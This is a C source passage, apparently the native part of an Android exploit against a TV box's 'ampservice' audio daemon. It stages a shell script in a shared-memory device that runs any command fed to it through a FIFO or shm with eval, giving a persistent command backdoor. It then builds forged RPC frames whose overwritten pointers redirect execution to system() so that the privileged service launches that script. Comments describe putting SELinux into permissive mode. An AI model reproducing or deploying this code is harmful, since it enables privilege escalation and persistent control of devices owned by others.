     * the mb_cmd cap (0x00-0x5f is unused, below the table).
     * Only sh builtins are usable in the daemon — toolbox applets are
     * SELinux-denied inside ampservice (dd/mknod/sleep all fail).
     * NEVER write shm with `>`: O_TRUNC physically shrinks the arena
     * object (verified live: `echo>` drops wc -c to 1 and re-extending
     * returns zeroed pages) and ampservice then SIGBUSes on the first
     * table access past the shrunken size — the real root cause of the
     * crashes on TV-on.
     * The channel upgrades itself to a FIFO: at daemon start SELinux is
     * still enforcing and the fifo cannot exist yet (toolbox exec denied;
     * the keeper thread creates it natively once permissive lands), so
     * the loop starts on the shm poll and switches to `read` on the fifo
     * the moment it appears — blocking in kernel, zero CPU.
     * The shm path is THROTTLED by an arithmetic countdown: the pre-fifo
     * window used to be an unthrottled open/read EOF spin that hammered
     * the amp driver thousands of times a second; on a churning boot it
         * stretched to minutes and starved binder until the box wedged
     * (27nov post-debloat freeze). The countdown keeps driver access to
     * ~tens/sec — enough for sub-100ms command latency. The sh mknod
     * retry survives as a fallback only (every ~300 polls) — the keeper
     * thread is the primary fifo source. The shm fallback keeps the
     * non-truncating `<>` clear. */
    {
        const char*sc=
            "umask 0\n"
            ":>/dev/amp/o\n"
            "i=0\n"
            "while :;do\n"
            "if [ -p /dev/amp/m ];then\n"
            "read c</dev/amp/m||continue\n"
            "[ \"${c#!}\" = \"$c\" ]&&continue\n"
            "eval \"${c#!}\">/dev/amp/o 2>&1\n"
            "echo END>>/dev/amp/o\n"
            "else\n"
            "i=$((i+1))\n"
            "[ $i -gt 10 ]&&{ i=0;/system/bin/mknod /dev/amp/m p 2>/dev/null;/system/bin/chmod 666 /dev/amp/m 2>/dev/null;}\n"
            "c=\n"
            "read c</dev/amp/shm\n"
            "[ \"$c\" ]&&[ \"${c#!}\" != \"$c\" ]&&(exec 9<>/dev/amp/shm;echo>&9;eval \"${c#!}\">/dev/amp/o 2>&1;echo END>>/dev/amp/o)\n"
            "d=15000\n"
            "while [ $d -gt 0 ];do d=$((d-1));done\n"
            "fi\n"
            "done\n"
            "exit\n";
        int sn=strlen(sc);
        int h=open("/dev/amp/shm_dbg",O_WRONLY);
        int wr2=h<0?-1:(int)write(h,sc,sn);
        if(h>=0)close(h);
        lg("script n=%d dbg_write=%d\n",sn,wr2);
        jdexsz=sn;
        /* heal: one no-trunc byte at the last offset restores the arena
         * size after any earlier session's `>` truncation. */
        unsigned char z=0;
        shm_write_at(&z,1,0x13ffff);
    }

    {
        unsigned char r1[256], r2[256], r4[256], g3[2048];
        unsigned char az8[8]={0};
        int L1=craft(r1,0,"factory",7,"Ping",az8,8);
        int L2=craft(r2,0xabad0001,"factory",7,"Ping",az8,8);
        int L4=craft(r4,0,"factory",7,"Ping",az8,8);
        unsigned char az[0x200];memset(az,0,sizeof az);
        int L3=craft(g3,0xdead6000,(unsigned char*)&K,4,"GetSTC",az,0x1c0);
        unsigned aoff=L3-0x1c0;

        int rq=ring_quiet(8000);
        lg("ring_quiet=%d\n",rq);
        pwrite_rec(K+0x2c,r2,L2);

        char cmds[2][64];int ncmd=0;
        /* `sh /dev/amp/shm_dbg` reads the staged daemon — shm_dbg is the
         * safe staging file (see above). Foreground variant parks the
         * GetSTC frame in system(); the detached `&` variant lets the
         * RPC complete (boot5: pr=1, no watchdog trip). files/detach
         * selects. */
        if(access("/data/data/x.y/files/detach",F_OK)==0)
            strncpy(cmds[ncmd++],"sh /dev/amp/shm_dbg &",63);
        else if(jdexsz>0)strncpy(cmds[ncmd++],"sh /dev/amp/shm_dbg",63);
        /* keep kicks from blocking when ampservice's mailbox dies mid-run */
        {struct timeval tv={0,300000};setsockopt(dbfd,SOL_SOCKET,SO_SNDTIMEO,&tv,sizeof tv);}

        for(int ci=0;ci<ncmd;ci++){
            char*cmd=cmds[ci];
            unsigned wr0=tx[12];
            unsigned wr3=wr0+L1;
            unsigned R=tx_sva+wr3+aoff;
            unsigned char*B=g3+aoff;
            memset(B,0,0x1c0);
            *(unsigned*)(B+0x14)=R+0x180;
            *(unsigned*)(B+0x54)=R+0xC0;
            *(unsigned*)(B+0x94)=R+0xC0;
            *(unsigned*)(B+0x18)=R+0x80;
            *(unsigned*)(B+0x58)=R+0x80;
            *(unsigned*)(B+0x98)=R+0x80;
            for(int i=0;i<3;i++){
                unsigned char*g=B+0xC0+0x40*i;
                memcpy(g,cmd,strlen(cmd)+1);
                *(unsigned*)(g+0x30)=system;
                *(unsigned*)(g+0x34)=1;
                *(unsigned*)(g+0x3c)=1;
            }
            *(unsigned*)(r1+L1-4)=R+0x40;
            pwrite_rec(K+0x58,r1,L1);
            minject(g3,L3);
            body=0;
            int pr=probe_reply(0xdead6000,1200,&body);
            lg("[%d] getstc pr=%d cmd=%s\n",ci+1,pr,cmd);
            pwrite_rec(K+0x58,r4,L4);
        }
    }
    lg("DONE nsplat=%d\n",nsplat);
    flush_log_shm();
    plant_stage();
out:
    flush_log_shm();
    if(libdir)(*env)->ReleaseStringUTFChars(env,jlibdir,libdir);
    if(dexp)(*env)->ReleaseStringUTFChars(env,jdex,dexp);
    return (*env)->NewStringUTF(env,logbuf);
}
